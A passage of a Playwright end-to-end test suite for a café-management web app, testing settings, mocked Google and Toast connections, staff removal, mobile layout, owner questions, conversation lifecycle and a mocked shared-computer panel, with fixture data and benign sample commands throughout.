    await capture(page, "learned-note-forgotten-before-catalog", testInfo);
    await expect(page.locator(".g-row.static")).toHaveCount(1, { timeout: 750 });
  } finally {
    lessonHold.release();
    await Promise.race([lessonRead.catch(() => {}), page.waitForTimeout(1500)]);
    await lessonHold.unroute();
  }
});

test("changes appearance and avatar family immediately, then signs out from Settings", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await page.getByRole("button", { name: /Settings and account/ }).click();
  await page.getByRole("button", { name: "Dark" }).click();
  await expect(page.locator("html")).toHaveAttribute("data-theme", "dark");
  const family = page.getByRole("group", { name: "Employee avatars" }).getByRole("button", { name: "Ceramics" });
  const familyHold = await holdNextRequest(page, "**/auth/v1/user*", request => request.method() === "PUT");
  const familyResponse = page.waitForResponse(response => response.request().method() === "PUT" && response.url().includes("/auth/v1/user"), { timeout: 5000 });
  try {
    const familyStarted = Date.now();
    await family.click();
    await familyHold.started;
    await capture(page, "settings-avatar-family-before-auth-confirm", testInfo);
    await expect(family).toHaveAttribute("aria-pressed", "true", { timeout: 750 });
    expect(Date.now() - familyStarted).toBeLessThan(1500);
    await page.keyboard.press("Escape");
    await page.getByRole("button", { name: /Settings and account/ }).click();
    await expect(family).toHaveAttribute("aria-pressed", "true");
    await expect(family).toBeDisabled();
    await expect(page.getByRole("switch", { name: "Ambient light on the home screen" })).toBeDisabled();
  } finally {
    familyHold.release();
    await Promise.race([familyResponse.catch(() => {}), page.waitForTimeout(1500)]);
    await familyHold.unroute();
  }
  await expect(family).toHaveAttribute("aria-pressed", "true");
  await expect(family).toBeEnabled();
  await capture(page, "settings-dark", testInfo);
  await page.keyboard.press("Escape");
  await page.getByRole("button", { name: /Settings and account/ }).click();
  await expect(page.getByRole("button", { name: "Dark" })).toHaveAttribute("aria-pressed", "true");
  await expect(family).toHaveAttribute("aria-pressed", "true");
  await page.keyboard.press("Escape");
  await page.reload();
  await expect(page.locator("html")).toHaveAttribute("data-theme", "dark");
  await page.getByRole("button", { name: /Settings and account/ }).click();
  await expect(page.getByRole("button", { name: "Dark" })).toHaveAttribute("aria-pressed", "true");
  await expect(family).toHaveAttribute("aria-pressed", "true");
  await page.keyboard.press("Escape");
  const searchButton=page.getByRole("button",{name:/^Search/});
  await searchButton.click();
  await expect(page.getByRole("combobox",{name:"Search conversations, people and pages"})).toBeFocused();
  await page.keyboard.press("Escape");
  await expect(searchButton).toBeFocused();
  await page.keyboard.press("Control+k");
  await page.fill("#palette-q", "no-matching-destination-fixture");
  await expect(page.getByRole("combobox",{name:"Search conversations, people and pages"})).toHaveAttribute("aria-expanded","false");
  await page.fill("#palette-q", "Saturday");
  await expect(page.getByRole("combobox",{name:"Search conversations, people and pages"})).toHaveAttribute("aria-expanded","true");
  await page.keyboard.press("Enter");
  await expect(page.locator(".title-pill")).toContainText("Luna");
  await page.getByRole("button", { name: /Settings and account/ }).click();
  await page.getByRole("button", { name: "Account", exact: true }).click();
  await page.getByRole("button", { name: "Sign out" }).click();
  await expect(page.getByRole("button", { name: "Sign in" })).toBeVisible();
});

test("updates ambient preference immediately and rolls back a rejected Auth write", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await page.getByRole("button", { name: /Settings and account/ }).click();
  const toggle = page.getByRole("switch", { name: "Ambient light on the home screen" });
  const initial = await toggle.getAttribute("aria-checked");
  const hold = await holdNextRequest(page, "**/auth/v1/user*", request => request.method() === "PUT");
  const response = page.waitForResponse(result => result.request().method() === "PUT" && result.url().includes("/auth/v1/user"));
  try {
    await toggle.click();
    await hold.started;
    await capture(page, "settings-ambient-before-auth-confirm", testInfo);
    await expect(toggle).toHaveAttribute("aria-checked", initial === "true" ? "false" : "true", { timeout: 750 });
  } finally {
    hold.release();
    await Promise.race([response.catch(() => {}), page.waitForTimeout(1500)]);
    await hold.unroute();
  }

  const confirmed = await toggle.getAttribute("aria-checked");
  await page.route("**/auth/v1/user*", async route => {
    if (route.request().method() === "PUT") {
      await route.fulfill({ status: 500, contentType: "application/json", body: JSON.stringify({ message: "Fixture Auth rejection" }) });
    } else await route.continue();
  });
  await toggle.click();
  await expect(toggle).toHaveAttribute("aria-checked", confirmed, { timeout: 3000 });
  await expect(page.locator(".toast")).toContainText("That setting wasn't saved");
  await page.unroute("**/auth/v1/user*");
});

test("one Google account connection returns through the existing owner workspace and shows only granted services", async ({ page }, testInfo) => {
  // Synthetic provider return only. Actual Google authorization and native
  // MCP reads require the owner's independently authorized test account.
  await signIn(page);
  let summary = { state: "disconnected", services: [] };
  let starts = 0, completions = 0, disconnects = 0;
  await page.route("**/api/workspace/google", async route => {
    const request = route.request();
    expect(request.headers().authorization).toMatch(/^Bearer /);
    if (request.method() === "POST") {
      const input = request.postDataJSON();
      if (input.action === "start") {
        starts++;
        return route.fulfill({json:{url:"https://accounts.google.com/o/oauth2/v2/auth?state=fixture-owner-consent"}});
      }
      expect(input).toEqual({action:"complete",state:"fixture-owner-consent",code:"fixture-code",iss:"https://accounts.google.com"});
      completions++;
      summary = {state:"connected",account:"owner@example.test",services:["drive","sheets","docs"]};
    } else if (request.method() === "DELETE") {
      disconnects++;
      summary = {state:"disconnected",services:[]};
    }
    return route.fulfill({json:summary});
  });
  await page.route("https://accounts.google.com/**", route => route.fulfill({status:303,
    headers:{location:url()+"/#google-consent?state=fixture-owner-consent&code=fixture-code&iss=https%3A%2F%2Faccounts.google.com"}}));
  if (!desktop(testInfo)) await page.getByRole("button",{name:/Open menu/}).click();
  await page.getByRole("button",{name:"Connections",exact:true}).click();
  const available = page.getByRole("region",{name:"Available connections"});
  const connected = page.getByRole("region",{name:"Connected",exact:true});
  const connect = available.getByRole("button",{name:"Connect Google",exact:true});
  await expect(connect).toHaveCount(1);
  await expect(connect).toBeVisible();
  await expect(connect).toBeEnabled();
  await expect(connect.getByText("Connect",{exact:true})).toBeVisible();
  await expect(connect).toHaveClass("lrow conn");
  await expect(connect).toContainText("Gmail, Drive, Calendar, Sheets and Docs");
  const mark = connect.locator(".google-mark");
  await expect(mark).toBeVisible();
  // The branded asset is local, not a third-party runtime image request.
  await expect.poll(() => mark.evaluate(async node => {
    const url = getComputedStyle(node).backgroundImage.match(/url\(["']?([^"')]+)["']?\)/)?.[1];
    if (!url || !url.includes("google-mark")) return false;
    const image = new Image();
    image.src = url;
    try { await image.decode(); return image.naturalWidth > 0; } catch { return false; }
  })).toBe(true);
  expect((await connect.boundingBox()).height).toBeGreaterThanOrEqual(44);
  await noHorizontalScroll(page);
  await capture(page,"google-connect-visible",testInfo);
  // Click the actual Google account row, not a detached button below it.
  await connect.getByText("Google",{exact:true}).click();
  const google=connected.getByRole("button",{name:"Google",exact:true});
  await expect(google.getByText("Connected",{exact:true})).toBeVisible({timeout:30000});
  await expect(page).toHaveURL(/#connections$/);
  expect(starts).toBe(1); expect(completions).toBe(1);
  await expect(google).toContainText("owner@example.test");
  await expect(google).toContainText("Drive, Sheets, Docs");
  await expect(google).not.toContainText("Gmail, Drive, Calendar");
  await noHorizontalScroll(page);
  await capture(page,"google-one-account-partial-grant",testInfo);
  await page.reload();
  await expect(google.getByText("Connected",{exact:true})).toBeVisible();
  expect(completions).toBe(1);
  await google.click();
  // Asked first. The answer that comes first to hand keeps it.
  const sure=page.getByRole("alertdialog");
  await page.getByRole("button",{name:"Disconnect Google"}).click();
  await expect(sure).toContainText("Are you sure you want to disconnect Google?");
  await sure.getByRole("button",{name:"Keep it connected"}).click();
  await expect(sure).toHaveCount(0);
  expect(disconnects).toBe(0);
  await page.getByRole("button",{name:"Disconnect Google"}).click();
  await sure.getByRole("button",{name:"Disconnect",exact:true}).click();
  await expect(connect.getByText("Connect",{exact:true})).toBeVisible();
  // The way back is where the owner still is.
  await expect(page.locator("aside.panel").getByRole("button",{name:"Connect Google"})).toBeVisible();
  expect(disconnects).toBe(1);
  await capture(page,"google-disconnected",testInfo);
});

test("Toast is shown as Toast with its real state, asks before it is disconnected, and can be connected again", async ({ page }, testInfo) => {
  // Synthetic provider only. What Toast and the saved rows answer is covered by the account and HTTP tests.
  await signIn(page);
  const locations = [{ id: "00000000-0000-4000-8000-0000000000a1", name: "Main Street" }];
  let summary = { state: "connected", locations }, refuse = true; const sent = [];
  await page.route("**/api/workspace/toast", async route => {
    const request = route.request();
    if (request.method() === "DELETE") { sent.push("disconnect"); summary = { state: "disconnected", locations, saved: true }; }
    if (request.method() === "POST") {
      sent.push(request.postDataJSON());
      if (refuse) { refuse = false; return route.fulfill({ status: 409, json: { error: "Toast didn't accept this client ID and client secret. Check both and try again." } }); }
      summary = { state: "connected", locations };
    }
    return route.fulfill({ json: summary });
  });
  await page.goto(url() + "/#connections");
  const connected = page.getByRole("region", { name: "Connected", exact: true }), available = page.getByRole("region", { name: "Available connections" });
  const panel = page.locator("aside.panel"), sure = page.getByRole("alertdialog");
  await expect(connected.getByRole("button", { name: "Toast", exact: true })).toContainText("Connected", { timeout: 20_000 });
  await expect(page.getByText(/records$/)).toHaveCount(0);
  await noHorizontalScroll(page);
  await capture(page, "toast-connected", testInfo);
  await connected.getByRole("button", { name: "Toast", exact: true }).click();
  await panel.getByRole("button", { name: "Disconnect Toast" }).click();
  await expect(sure).toContainText("Are you sure you want to disconnect Toast?");
  await capture(page, "toast-are-you-sure", testInfo);
  await sure.getByRole("button", { name: "Keep it connected" }).click();
  expect(sent).toEqual([]);
  await panel.getByRole("button", { name: "Disconnect Toast" }).click();
  await sure.getByRole("button", { name: "Disconnect", exact: true }).click();
  await expect(panel.getByRole("button", { name: "Connect again" })).toBeVisible();
  // New keys: what Toast refuses is said, and what was typed stays.
  await panel.getByLabel("Client ID").fill("client-1");
  await panel.getByLabel("Client secret").fill("fixture-value");
  await panel.getByLabel("Location GUID").fill("00000000-0000-4000-8000-000000000002");
  await expect(panel.getByLabel("Client secret")).toHaveAttribute("type", "password");
  await noHorizontalScroll(page);
  await capture(page, "toast-connect", testInfo);
  await panel.getByRole("button", { name: "Connect Toast" }).click();
  await expect(panel.getByRole("alert")).toContainText("Toast didn't accept");
  await expect(panel.getByLabel("Client ID")).toHaveValue("client-1");
  await panel.getByRole("button", { name: "Connect again" }).click();
  await expect(panel.locator(".kv")).toContainText("Connected");
  expect(sent).toEqual(["disconnect", { action: "connect", clientId: "client-1", clientSecret: "fixture-value", locations: [{ id: locations[0].id, restaurantId: "00000000-0000-4000-8000-000000000002" }] }, { action: "reconnect" }]);
  // Not reached is not disconnected: it stays where it was, and nobody is asked to connect it.
  summary = { state: "unreachable", locations };
  await page.reload();
  await expect(connected.getByRole("button", { name: /^Toast/ })).toContainText("Can’t be reached", { timeout: 20_000 });
  await expect(available.getByRole("button", { name: /Toast/ })).toHaveCount(0);
  await capture(page, "toast-not-reached", testInfo);
  // Keys that Toast refuses can be replaced, and the owner can also just end the connection.
  summary = { state: "needs-reconnect", locations };
  await page.reload();
  await available.getByRole("button", { name: "Toast, Reconnect" }).click({ timeout: 20_000 });
  await expect(panel.getByLabel("Client ID")).toBeVisible();
  await panel.getByRole("button", { name: "Disconnect Toast" }).click();
  await sure.getByRole("button", { name: "Disconnect", exact: true }).click();
  await expect(panel.getByRole("button", { name: "Connect again" })).toBeVisible();
  await expect(panel.getByRole("button", { name: "Disconnect Toast" })).toHaveCount(0);
  await capture(page, "toast-reconnect", testInfo);
  // A café on another till is offered Toast and never told that it is connected.
  summary = { state: "disconnected", locations, saved: false };
  await page.reload();
  await expect(available.getByRole("button", { name: "Connect Toast", exact: true })).toBeVisible({ timeout: 20_000 });
  await expect(page.getByRole("region", { name: "Connected", exact: true }).getByRole("button", { name: /Toast/ })).toHaveCount(0);
});

test("removing someone from the staff asks first, and says so when it didn't work", async ({ page }, testInfo) => {
  await signIn(page);
  let staff = [{ id: "00000000-0000-4000-8000-0000000000c1", name: "Sam Rivera", email: "sam@example.test" }], fail = true, asked = 0;
  await page.route("**/api/workforce/staff", route => route.fulfill({ json: { staff } }));
  await page.route("**/api/workforce/staff/*", route => {
    if (route.request().method() !== "DELETE") return route.fallback();
    asked++;
    if (fail) { fail = false; return route.fulfill({ status: 503, json: { error: "Sam wasn't removed. Try again." } }); }
    staff = [];
    return route.fulfill({ status: 204 });
  });
  await page.goto(url() + "/#team");
  const section = page.locator(".staff-section"), sure = page.getByRole("alertdialog", { name: "Remove Sam Rivera?" });
  const remove = section.getByRole("button", { name: "Remove", exact: true });
  await remove.click();
  await capture(page, "staff-are-you-sure", testInfo);
  await sure.getByRole("button", { name: "Cancel" }).click();
  expect(asked).toBe(0);
  await remove.click();
  await sure.getByRole("button", { name: "Remove", exact: true }).click();
  await expect(section.getByRole("alert")).toContainText("Sam wasn't removed");
  await expect(section).toContainText("Sam Rivera");
  await remove.click();
  await sure.getByRole("button", { name: "Remove", exact: true }).click();
  await expect(section).not.toContainText("Sam Rivera");
  await expect(section.getByRole("alert")).toHaveCount(0);
});

test("mobile: navigates with the drawer and reads a conversation without sideways scrolling", async ({ page }, testInfo) => {
  test.skip(desktop(testInfo));
  await signIn(page);
  await expect(page.locator(".rail")).toBeHidden();
  await noHorizontalScroll(page);
  await capture(page, "home-light", testInfo);
  const menu = page.getByRole("button", { name: /Open menu/ });
  const menuBox=await menu.boundingBox();
  expect(menuBox.width).toBeGreaterThanOrEqual(44);
  expect(menuBox.height).toBeGreaterThanOrEqual(44);
  await menu.click();
  const navigation=page.getByRole("dialog", { name: "Navigation" });
  await expect(navigation).toBeVisible();
  await expect(page.locator(".rail .emp-item").first()).toBeVisible();
  await expect.poll(()=>navigation.evaluate(node=>node.contains(document.activeElement))).toBe(true);
  // Radix hides the background opener from the accessibility tree while
  // the modal is open. Measure each control while it is actionable.
  const close=page.getByRole("button", { name: "Close menu" });
  const closeBox=await close.boundingBox();
  expect(closeBox.width).toBeGreaterThanOrEqual(44);
  expect(closeBox.height).toBeGreaterThanOrEqual(44);
  await close.click();
  await expect(menu).toBeFocused();
  await expect(page.locator(".rail")).toBeHidden();
  await menu.click();
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await expect(page.getByRole("dialog", { name: "Navigation" })).toHaveCount(0);
  await expect(page.locator(".title-pill")).toContainText("Luna");
  await loadUntilVisible(page, page.locator('[data-aui="root"] table').first());
  await noHorizontalScroll(page);
  // The official attachment and dictation controls belong to the same toolbar.
  const attachment = page.getByRole("button", { name: "Attach a file" });
  const dictate = page.getByRole("button", { name: "Dictate", exact: true });
  const send = page.locator(".aui-composer-root .aui-composer-send").last();
  await expect(attachment).toBeVisible();
  await expect(send).toBeVisible();
  const attachmentBox = await attachment.boundingBox(), sendBox = await send.boundingBox();
  for(const box of [attachmentBox,sendBox]){
    expect(box.width).toBeGreaterThanOrEqual(44);
    expect(box.height).toBeGreaterThanOrEqual(44);
  }
  expect(Math.abs(attachmentBox.y + attachmentBox.height / 2 - sendBox.y - sendBox.height / 2)).toBeLessThan(4);
  expect(sendBox.x).toBeGreaterThan(attachmentBox.x + attachmentBox.width);
  if (await dictate.isVisible()) {
    const micBox = await dictate.boundingBox();
    expect(micBox.width).toBeGreaterThanOrEqual(44);
    expect(micBox.height).toBeGreaterThanOrEqual(44);
    expect(Math.abs(micBox.y + micBox.height / 2 - sendBox.y - sendBox.height / 2)).toBeLessThan(4);
    expect(micBox.x).toBeGreaterThanOrEqual(attachmentBox.x + attachmentBox.width);
  }
  await capture(page, "thread-light", testInfo);
  await page.emulateMedia({ colorScheme: "dark" });
  await capture(page, "thread-dark", testInfo);
  await page.getByRole("button", { name: /Open menu/ }).click();
  await page.locator(".rail .emp-item", { hasText: "Maya" }).click();
  await expect(page.locator(".profile-hero h1")).toHaveText("Maya");
  await noHorizontalScroll(page);
  await capture(page, "profile-dark", testInfo);
});

test("keeps a native owner question open after its turn ends, then closes it when the owner writes again", async ({ page }, testInfo) => {
  await page.goto(url() + "/");
  await page.fill("#email", ownerEmail);
  await page.fill("#password", ownerPassword);
  await page.getByRole("button", { name: "Sign in" }).click();
  const waitingCount = async () => {
    const heading = (await page.locator(".lede b").textContent()) ?? "";
    const count = heading.match(/^(One|\d+) decisions? needs? you\./);
    return count ? Number(count[1] === "One" ? 1 : count[1]) : /all caught up|Nothing needs you/i.test(heading) ? 0 : -1;
  };
  await expect.poll(waitingCount).toBeGreaterThanOrEqual(0);
  const before = await waitingCount();
  await page.getByRole("textbox", { name: /Message Luna/ }).fill("Ask which day I want deliveries checked");
  await page.locator(".aui-composer-root").getByRole("button", { name: "Send", exact: true }).click();
  const answer = page.getByRole("button", { name: "Tuesday", exact: true });
  await expect(answer).toBeEnabled();
  // Exercise the same outstanding native question on the other surfaces,
  // including a reopened thread, before cancellation settles it.
  await page.goto(url() + "/#work");
  const pending = page.locator("section[aria-label='Needs you'] :is(.decision:visible,.lrow)", { hasText: "Which day should I verify deliveries?" });
  await expect(pending).toHaveCount(1);
  await page.goto(url() + "/");
  await expect.poll(waitingCount).toBe(before + 1);
  await page.reload();
  await expect.poll(waitingCount).toBe(before + 1);
  if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
  await expect(page.locator(".rail .emp-item", { hasText: "Luna" })).toContainText("Waiting for you");
  await page.locator(".rail .emp-item", { hasText: "Luna" }).click();
  await expect(page.locator(".profile-hero [role=status]")).toContainText("Waiting for you");
  await page.locator(".pulse-row button", { hasText: "Needs you" }).click();
  await expect(page.locator(".lrow", { hasText: "Which day should I verify deliveries?" })).toHaveCount(1);
  await page.locator(".lrow", { hasText: "Which day should I verify deliveries?" }).click();
  await expect(answer).toBeEnabled();
  // The employee's turn has ended; the question still waits for the owner.
  await expect(page.locator(".aui-composer-root").getByRole("button",{name:"Stop",exact:true})).toHaveCount(0);
  await page.getByRole("textbox", { name: /Message Luna/ }).fill("Never mind, skip the delivery check for now");
  await page.locator(".aui-composer-root").getByRole("button", { name: "Send", exact: true }).click();
  // Closed, it still reads as the question it was, with no controls left to answer it.
  const closed = await ownerCard(page, "Closed without an answer");
  await expect(closed).toContainText("Which day should I verify deliveries?");
  await expect(answer).toHaveCount(0);
  await page.reload();
  await ownerCard(page, "Closed without an answer");
  await expect(answer).toHaveCount(0);
  await page.goto(url() + "/#work");
  await expect(page.locator("section[aria-label='Needs you'] :is(.decision:visible,.lrow)", { hasText: "Which day should I verify deliveries?" })).toHaveCount(0);
  await page.goto(url() + "/");
  await expect.poll(waitingCount).toBe(before);
});

test("answers an open question in the owner's own words, once, and keeps it answered after reload", async ({ page }, testInfo) => {
  await page.goto(url() + "/");
  await page.fill("#email", ownerEmail);
  await page.fill("#password", ownerPassword);
  await page.getByRole("button", { name: "Sign in" }).click();
  const composer = page.getByRole("textbox", { name: /Message Luna/ });
  await expect(composer).toBeVisible({ timeout: 30_000 });
  const send = page.locator(".aui-composer-root").getByRole("button", { name: "Send", exact: true });
  const answers = [];
  page.on("request", request => {
    if (request.method() === "POST" && request.url().endsWith("/tool-results")) answers.push(request.postDataJSON());
  });
  await composer.fill("Check whether we have enough oat milk for tomorrow");
  await send.click();
  await expect(page.getByText("I need today's stock count and the target.")).toBeVisible();
  // One open question: its words, one line to answer on, Send and Skip this. Nothing else to fill in.
  const card = questionCard(page, "How many liters of oat milk do we have");
  await expect(card.getByRole("textbox")).toHaveCount(1);
  await expect(card.getByRole("button", { name: "Skip this", exact: true })).toBeVisible();
  await page.reload();
  await expect(card.getByRole("textbox")).toHaveCount(1, { timeout: 15_000 });
  expect(answers).toHaveLength(0);
  await noHorizontalScroll(page);
  await capture(page, "question-open", testInfo);
  await answerQuestion(card, { text: "We have 3 liters and need 12 liters" });
  const answered = page.getByText("Reorder 9 liters of oat milk.");
  await expect(answered).toBeVisible();
  expect(answers).toEqual([expect.objectContaining({ output: { answers: { stock: {
    question: "How many liters of oat milk do we have, and how many do we need for tomorrow?", text: "We have 3 liters and need 12 liters" } } } })]);
  await ownerCard(page, "We have 3 liters and need 12 liters");
  await page.reload();
  await expect(answered).toBeVisible();
  await expect(card.getByRole("textbox")).toHaveCount(0);
  expect(answers).toHaveLength(1);
});


test("native remote thread lifecycle and feedback persist across reload", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  const initial = "Remote thread acceptance check";
  const renamed = "Remote thread acceptance renamed";
  const composer = page.locator(".aui-composer-root textarea");
  await composer.fill(initial);
  await composer.press("Enter");
  await expect(page.locator("[data-slot=aui_user-message-root]").first()).toContainText(initial, { timeout: 20_000 });
  await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText("I've started on this", { timeout: 20_000 });
  const positive = page.getByRole("button", { name: "Good response" }).last();
  const negative = page.getByRole("button", { name: "Bad response" }).last();
  await expect(positive).toBeVisible();
  const saved = page.waitForResponse((r) => r.url().endsWith("/feedback") && r.request().method() === "POST");
  await positive.click();
  expect((await saved).ok()).toBeTruthy();
  await page.reload();
  await expect(positive).toHaveAttribute("aria-pressed", "true", { timeout: 30_000 });
  const changed = page.waitForResponse((r) => r.url().endsWith("/feedback") && r.request().method() === "POST");
  await negative.click();
  expect((await changed).ok()).toBeTruthy();
  await page.reload();
  await expect(negative).toHaveAttribute("aria-pressed", "true", { timeout: 30_000 });

  async function openActions(title) {
    const actions = page.getByRole("button", { name: "Actions for " + title, exact: true });
    const more = page.getByRole("button", { name: "Load more conversations" });
    for (let i = 0; i < 10 && !(await actions.isVisible()); i++) {
      if (!(await more.isVisible()) || !(await more.isEnabled())) break;
      await more.click();
      await page.waitForTimeout(100);
    }
    await actions.click();
  }
  await openActions(initial);
  await page.getByRole("menuitem", { name: "Rename" }).click();
  const naming = page.getByRole("textbox", { name: "Rename thread" });
  await naming.fill(renamed);
  const rename = page.waitForResponse((r) => r.url().endsWith("/thread") && r.request().method() === "PATCH");
  await naming.press("Enter");
  expect((await rename).ok()).toBeTruthy();
  await page.reload();
  await openActions(renamed);
  const archive = page.waitForResponse((r) => r.url().endsWith("/thread") && r.request().method() === "PATCH");
  await page.getByRole("menuitem", { name: "Archive", exact: true }).click();
  expect((await archive).ok()).toBeTruthy();
  await expect(page.locator(".sect", { hasText: "Archived" })).toBeVisible();
  await page.reload();
  await openActions(renamed);
  const unarchive = page.waitForResponse((r) => r.url().endsWith("/thread") && r.request().method() === "PATCH");
  await page.getByRole("menuitem", { name: "Unarchive" }).click();
  expect((await unarchive).ok()).toBeTruthy();
  await expect(page.locator(".sect", { hasText: "Archived" })).toHaveCount(0);
  await openActions(renamed);
  const remove = page.getByRole("menuitem", { name: "Delete" });
  await expect(remove).toBeVisible();
  // A background rail refresh used to unmount the menu between actions.
  const refresh = await holdNextRequest(page, "**/api/managed-conversations?limit=20", r => r.method() === "GET");
  try {
    // A real external write invalidates the rail. An unchanged foreground no longer does.
    const priorWrite = (await unarchive).request();
    const external = await page.request.patch(priorWrite.url(), {
      headers: { authorization: priorWrite.headers().authorization }, data: { title: renamed },
    });
    expect(external.ok()).toBeTruthy();
    await page.evaluate(() => document.dispatchEvent(new Event("visibilitychange")));
    await refresh.started;
    await expect(remove).toBeVisible();
  } finally {
    refresh.release();
    await refresh.unroute();
  }
  await remove.click();
  const deletion = page.waitForResponse((r) => r.url().endsWith("/thread") && r.request().method() === "DELETE");
  await page.getByRole("alertdialog", { name: "Delete this conversation?" }).getByRole("button", { name: "Delete" }).click();
  expect((await deletion).status()).toBe(204);
  await expect(page.getByRole("button", { name: "Actions for " + renamed, exact: true })).toHaveCount(0);
});


test("opens and reloads a native conversation even when the workspace catalog fails", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await page.route("**/api/managed-conversations", (route) => route.fulfill({
    status: 503, contentType: "application/json", body: JSON.stringify({ error: "Fixture catalog unavailable" }),
  }));
  const prompt = "Direct native thread while the workspace is unavailable";
  await page.locator(".aui-composer-root textarea").fill(prompt);
  await page.locator(".aui-composer-root textarea").press("Enter");
  await expect(page.locator("[data-slot=aui_user-message-root]").first()).toContainText(prompt, { timeout: 30_000 });
  await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText("I've started on this", { timeout: 30_000 });
  // The selected thread is not in the first native list page. Assistant UI's
  // own adapter must retrieve it once; the workspace catalog remains unavailable.
  await page.route(/\/api\/managed-conversations\?limit=20$/, (route) => route.fulfill({
    status: 200, contentType: "application/json", body: JSON.stringify({ conversations: [] }),
  }));
  const threadReads = [];
  page.on("request", (req) => {
    if (req.method() === "GET" && req.url().endsWith("/thread")) threadReads.push(req.url());
  });
  await page.reload();
  await expect(page.locator("[data-slot=aui_user-message-root]").first()).toContainText(prompt, { timeout: 30_000 });
  await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText("I've started on this", { timeout: 30_000 });
  expect(threadReads).toHaveLength(1);
});

test("a host's browser check on one request does not close a chat, and the app's own refusal does", async ({ page }, testInfo) => {
  await signIn(page);
  const events = /\/api\/managed-conversations\/[^/?]+\/events$/, gone = page.getByText("This conversation is unavailable. Check your sign-in and workspace access.");
  let checks = 2;
  await page.route(events, route => checks-- > 0
    ? route.fulfill({ status: 403, contentType: "text/html; charset=utf-8", body: "<!DOCTYPE html><title>Security Checkpoint</title>" }) : route.continue());
  if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await expectSavedThread(page);
  expect(checks).toBeLessThan(0);
  await expect(gone).toHaveCount(0);
  await page.unroute(events);
  await page.route(events, route => route.fulfill({ status: 403, contentType: "application/json", body: JSON.stringify({ error: "This conversation is unavailable." }) }));
  await page.reload();
  await expect(gone).toBeVisible();
});

// The café computer is the one computer (PR 163): the header icon opens one Computer panel whose Screen tab is the
// live computer, whose Terminal tab shows the employee's commands, and whose Files tab is its workspace. No OpenAI
// hosted computer, inline viewer or Larger button. The café computer itself is mocked at the app's own endpoint.
test("the café computer is one Computer panel: live screen with Take control, commands, files and full-window expand", async ({ page }, testInfo) => {
  await page.addInitScript(()=>{
    const original=window.fetch.bind(window);
    window.fetch=async(input,options)=>{
      const response=await original(input,options);
      if(!response.headers.get("content-type")?.includes("text/event-stream") || !response.url.endsWith("/events"))return response;
      const body=new Uint8Array(await response.arrayBuffer());
      return new Response(new ReadableStream({start(controller){
        controller.enqueue(body);
        options?.signal?.addEventListener("abort",()=>controller.close(),{once:true});
      }}),{headers:{"Content-Type":"text/event-stream"}});
    };
  });
  let off=false, lost=false, waiting=false;
  await signIn(page);
  await page.route("**/api/managed-conversations/*/events",async route=>{
    const response=await route.fetch({url:route.request().url().replace(/\/events$/,"")});
    const history=await response.json();
    if(!history.items)return route.fulfill({response});
    history.ownerBrowser=true; history.kind="conversation"; history.status="idle";
    const turn_id=history.latestTurn?.id??"fixture-turn";
    history.items.push(
      {id:"shell-run",turn_id,type:"mcp_call",status:"completed",name:"shell",server_label:"aicafe",
        command:"python3 -c 'print(sum(i*i for i in range(1,51))*37)'",cwd:"/home/tools/workspace",exit_code:0,duration_ms:41,output:"Exit code 0.\n1588225\n"},
      {id:"computer-step",turn_id,type:"mcp_call",status:"completed",name:"computer",server_label:"aicafe",
        arguments:{action:"open",url:"https://fixture.test"},output:{content:[{type:"text",text:"Done. Chrome shows fixture.test."}]}},
      {id:"computer-shared",turn_id,type:"mcp_call",status:"completed",name:"computer",server_label:"aicafe",
        arguments:{action:"screenshot",share:true},output:{imageId:"0b8f5a52-7a43-4c38-9f0a-2f3a8a0f1c11"}});
    if(waiting){
      history.status="requires_action"; history.activeTurnId=turn_id;
      history.items.push({id:"handoff",turn_id,type:"function_call",status:"completed",name:"request_desktop_handoff",call_id:"exec_handoff",
        arguments:{reason:"Sign in to the supplier's page",url:"https://fixture.test"}});
      history.approvals=[{id:"desktop:exec_handoff",turnId:turn_id,message:"Sign in to the supplier's page"}];
    }
    await route.fulfill({contentType:"text/event-stream",body:"data: "+JSON.stringify({type:"aicafe.session.snapshot",history})+"\n\n"});
  });
  let pictures=0;
  await page.route("**/api/workforce/images/0b8f5a52-7a43-4c38-9f0a-2f3a8a0f1c11",route=>pictures++ ? route.fulfill({contentType:"image/png",
    body:Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==","base64")}) : route.abort());
  const actions=[];
  let held;
  let files=[{path:"uploads/abc--menu.pdf",size:2048,modified:2},{path:"report.csv",size:21,modified:1}];
  await page.route("**/api/managed-conversations/*/desktop",async route=>{
    const {action}=route.request().postDataJSON();
    actions.push(action.type);
    if(lost&&action.type==="view")return route.abort();
    if(action.type==="files")return route.fulfill({json:{files}});
    if(action.type==="download")return route.fulfill({json:{path:action.path,data:Buffer.from("item,total\ncoffee,42\n").toString("base64")}});
    if(action.type==="upload"){files=[{path:action.path,size:13,modified:3},...files];return route.fulfill({json:{path:"/home/tools/workspace/"+action.path}});}
    if(action.type==="take")return route.fulfill({json:{lease:crypto.randomUUID()}});
    if(action.type==="stop"){await new Promise(r=>setTimeout(r,800));off=true;return route.fulfill({json:{stopped:true}});}
    if(action.type==="view"&&off)return route.fulfill({json:{expired:true}});
    // A short viewer pass, as the app's own endpoint issues it; the relay itself is not reached in this journey.
    const viewer={token:"fixture-token",scope:"fixture-scope",url:"wss://relay.invalid/ws"};
    if(action.type==="view")return route.fulfill({json:action.lease?{private:true,viewer}:{private:false,viewer,...(held?{held}:{})}});
    return route.fulfill({json:{}});
  });
  if(!desktop(testInfo))await page.getByRole("button",{name:/Open menu/}).click();
  await page.locator(".conv-item",{hasText:"Ready for Saturday's rush?"}).click();
  const thread=page.locator(".aui-thread-root");
  // The command and the screen step are one line in chat that opens the panel; the code and its output are only there.
  await expect(thread.getByText(/2 steps on the café computer · fixture\.test/)).toBeVisible({timeout:30_000});
